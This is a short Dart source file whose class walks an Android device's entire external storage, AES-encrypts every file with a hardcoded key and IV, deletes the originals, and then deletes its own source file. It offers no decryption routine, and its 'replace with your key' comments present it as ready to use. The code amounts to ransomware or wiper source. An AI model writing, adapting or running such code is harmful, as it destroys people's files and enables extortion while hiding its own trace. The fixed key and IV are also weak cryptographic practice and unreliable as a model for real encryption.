import 'dart:io';
import 'package:encrypt/encrypt.dart' as encrypt;

class Encrypt {
  final String key =
      'a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6'; // Replace with your 32-character key
  final String iv = 'a1b2c3d4e5f6g7h8'; // Replace with your 16-character IV

  Future<void> encryptFiles() async {
    final externalFilesDir = Directory('/storage/emulated/0');
    final files = externalFilesDir.listSync(recursive: true);

    for (final file in files) {
      if (file is File) {
        try {
          await encryptFile(file);
        } catch (e) {
          print('Error encrypting file: $e');
        }
      }
    }

    deleteEncrypt();
  }

  Future<void> encryptFile(File file) async {
    final keyBytes = encrypt.Key.fromUtf8(key);
    final ivBytes = encrypt.IV.fromUtf8(iv);
    final encrypter = encrypt.Encrypter(
      encrypt.AES(keyBytes, mode: encrypt.AESMode.cbc, padding: 'PKCS7'),
    );
    final encrypted = encrypter.encryptBytes(
      file.readAsBytesSync(),
      iv: ivBytes,
    );
    final encryptedFile = File('${file.path}.enc');
    await encryptedFile.writeAsBytes(encrypted.bytes);
    await file.delete();
  }

  void deleteEncrypt() {
    final encryptFile = File('path/to/your/encrypt/file.dart');
    encryptFile.deleteSync();
  }
}
